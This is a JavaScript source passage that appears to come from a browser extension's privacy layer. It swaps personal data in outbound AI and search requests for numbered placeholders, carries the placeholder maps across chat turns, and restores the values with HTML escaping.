const MAX_PII_VALUE_CHARS = 2000;

// The session's placeholder -> original map as a plain object (for the port).
export function placeholderMapFromSession(session) {
  if (!session || !session.byPlaceholder?.size) return null;
  return Object.fromEntries(session.byPlaceholder);
}

// Validates a map that came from the port or from storage / a backup.
export function sanitizePiiMap(raw) {
  if (!raw || typeof raw !== "object" || Array.isArray(raw)) return null;
  const out = {};
  let n = 0;
  for (const [key, value] of Object.entries(raw)) {
    if (n >= MAX_PII_MAP_ENTRIES) break;
    if (!PLACEHOLDER_KEY_RE.test(key) || typeof value !== "string" || value.length > MAX_PII_VALUE_CHARS) continue;
    out[key] = value;
    n++;
  }
  return n ? out : null;
}

// The part of `map` that `text` needs (its placeholders, and those inside their
// values), so a stored message keeps only what it uses.
export function usedPiiMap(text, map) {
  if (!map || typeof text !== "string" || !text.includes("[")) return null;
  const out = {};
  let frontier = text;
  for (let depth = 0; depth < 4 && frontier; depth++) {
    let next = "";
    for (const m of frontier.matchAll(PLACEHOLDER_RE)) {
      const key = `[${m[1]}#${m[2]}]`;
      if (key in out || !(key in map)) continue;
      out[key] = map[key];
      next += `${map[key]}\n`;
    }
    frontier = next;
  }
  return Object.keys(out).length ? out : null;
}

function sessionFromMap(map) {
  return { byPlaceholder: new Map(Object.entries(map)) };
}

// Plain-text restore (a translation shown with textContent, the copy source,
// history sent back to the worker - which redacts it again).
export function restoreWithMap(text, map) {
  if (!map || typeof text !== "string" || !text.includes("[")) return text;
  return restorePlaceholders(text, sessionFromMap(map));
}

const HTML_TEXT_ESCAPES = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" };
const escapedSessions = new WeakMap(); // map -> session whose values are HTML-escaped

// Restores placeholders in the TEXT NODES of an HTML string produced by
// markdownToHtml(): every "<" of the reply's own text is already "&lt;", so a
// literal "<...>" in the string is a tag the renderer generated. Tags are left
// alone, with one exception: an image's alt text (shown as a label, never
// requested). href / src - every address - keep their placeholders. Restored
// values are HTML-escaped, so a value can never become markup.
export function restoreInHtmlText(html, map) {
  if (!map || typeof html !== "string" || !html.includes("[")) return html;
  let session = escapedSessions.get(map);
  if (!session) {
    session = { byPlaceholder: new Map(Object.entries(map).map(([k, v]) => [k, v.replace(/[&<>"']/g, (c) => HTML_TEXT_ESCAPES[c])])) };
    escapedSessions.set(map, session);
  }
  if (!session.byPlaceholder.size) return html;
  return html.replace(/<[^>]*>|[^<]+/g, (segment) => {
    if (segment[0] !== "<") return restorePlaceholders(segment, session);
    return segment.replace(/(\balt=")([^"]*)(")/, (_m, open, value, close) => `${open}${restorePlaceholders(value, session)}${close}`);
  });
}

// Single choke point for EVERYTHING in an ASK payload that can leave the
// browser (provider requests and Tavily queries are both built from these
// fields). Every string leaf is redacted, so a field added to the payload later
// (e.g. factCheck.selectedText) is covered by default. Structural keys and
// binary image fields are left alone.
const STRUCTURAL_KEYS = new Set(["role", "type", "id", "requestId", "modelId", "tabId", "kind"]);
const NON_TEXT_KEYS = new Set(["images", "dataUrl", "imageUrls", "pageScreenshot"]);

function walkText(value, key, visit) {
  if (NON_TEXT_KEYS.has(key) || key === "piiMap") return;
  if (typeof value === "string") {
    visit(value);
    return;
  }
  if (Array.isArray(value)) {
    for (const item of value) walkText(item, key, visit);
    return;
  }
  if (value && typeof value === "object") {
    for (const [childKey, childValue] of Object.entries(value)) walkText(childValue, childKey, visit);
  }
}

// Assistant history turns travel with their placeholders intact plus `piiMap`
// instead of restoring raw values back into uncued prose (which caused Turn 2
// regex redaction to miss previously cue-redacted names, CVVs, or secrets).
// Seed the session from those maps so numbers stay consistent across turns and
// Turn 2's PII_MAP still knows them, resolve any cross-window collisions, and
// strip `piiMap` so originals never leave redactOutbound().
function seedSessionFromHistory(history, session) {
  if (!Array.isArray(history)) return history;
  if (session) {
    for (const h of history) {
      if (!h || typeof h !== "object" || h.role !== "assistant" || !h.piiMap) continue;
      const map = sanitizePiiMap(h.piiMap);
      if (!map) continue;
      for (const [ph, original] of Object.entries(map)) {
        const m = PLACEHOLDER_KEY_RE.exec(ph);
        if (m) reserveNumber(session, m[1], Number(m[2]));
        reservePlaceholders(original, session);
      }
    }
  }
  return history.map((h) => {
    if (!h || typeof h !== "object" || !("piiMap" in h)) return h;
    const { piiMap: rawMap, ...rest } = h;
    if (!session || h.role !== "assistant") return rest;
    const map = sanitizePiiMap(rawMap);
    if (!map) return rest;
    const remapped = new Map();
    for (const [ph, original] of Object.entries(map)) {
      const m = PLACEHOLDER_KEY_RE.exec(ph);
      if (!m) continue;
      const type = m[1];
      const key = `${type}\u0000${original}`;
      const existing = session.byKey.get(key);
      if (existing) {
        if (existing !== ph) remapped.set(ph, existing);
      } else if (!session.byPlaceholder.has(ph)) {
        session.byKey.set(key, ph);
        session.byPlaceholder.set(ph, original);
        reserveNumber(session, type, Number(m[2]));
      } else {
        remapped.set(ph, placeholderFor(session, type, original));
      }
    }
    if (remapped.size > 0 && typeof rest.content === "string") {
      rest.content = rest.content.replace(PLACEHOLDER_RE, (full, type, n) => remapped.get(`[${type}#${n}]`) ?? full);
    }
    return rest;
  });
}

function deepRedact(value, key, session) {
  if (NON_TEXT_KEYS.has(key)) return value;
  if (typeof value === "string") return STRUCTURAL_KEYS.has(key) ? value : redactSensitive(value, session);
  if (Array.isArray(value)) return value.map((v) => deepRedact(v, key, session));
  if (value && typeof value === "object") {
    const out = {};
    for (const [k, v] of Object.entries(value)) out[k] = deepRedact(v, k, session);
    return out;
  }
  return value;
}

export function redactOutbound(payload, session = null) {
  if (!payload || typeof payload !== "object") return payload;
  // Reserve every literal placeholder-shaped token in the whole payload BEFORE
  // any field is redacted, so a question and a page/history field cannot each
  // start number assignment at #1.
  if (session) walkText(payload, undefined, (text) => reservePlaceholders(text, session));
  const prepared = "history" in payload
    ? { ...payload, history: seedSessionFromHistory(payload.history, session) }
    : payload;
  const out = {};
  for (const [key, value] of Object.entries(prepared)) {
    out[key] = NON_TEXT_KEYS.has(key) || STRUCTURAL_KEYS.has(key)
      ? value
      : deepRedact(value, key, session);
  }
  return out;
}
